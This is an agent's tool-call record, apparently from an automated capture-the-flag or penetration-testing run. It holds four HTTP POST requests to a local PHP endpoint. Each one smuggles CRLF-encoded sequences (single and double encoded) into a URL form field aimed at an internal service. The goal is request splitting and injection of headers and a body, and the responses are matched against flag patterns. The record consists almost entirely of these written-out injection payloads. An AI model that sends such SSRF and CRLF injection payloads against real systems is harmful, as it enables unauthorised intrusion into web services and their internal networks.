# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"crlf_post_split","params":{"concurrent":1,"form":{"url":"http://skumodel:4455/sku_process%0d%0aContent-Length:13%0d%0a%0d%0Adata=TESTDATA"},"max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid URL|Phar|flag\\{|status","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"%0d%0a 编码换行尝试请求拆分并注入 Content-Length/body","tool_name":"do_http_request"},{"identifier":"crlf_header_only","params":{"concurrent":1,"form":{"url":"http://skumodel:4455/sku_process%0d%0aX-Test:1"},"max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid URL|Phar|flag\\{|status","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"%0d%0a 编码换行单头部注入对照","tool_name":"do_http_request"},{"identifier":"crlf_transfer_control","params":{"concurrent":1,"form":{"url":"http://skumodel:4455/sku_transfer%0d%0a%0d%0a"},"max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"TRF123|Invalid URL|404|status","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"已知可读端点附加 %0d%0a 对照，判断编码是否被解码","tool_name":"do_http_request"},{"identifier":"crlf_double_encoded","params":{"concurrent":1,"form":{"url":"http://skumodel:4455/sku_process%250d%250aX-Test:1"},"max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid URL|Phar|flag\\{|status","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"双重编码对照，区分一次/两次解码行为","tool_name":"do_http_request"}],"identifier":"crlf_encoded_batch"}
```

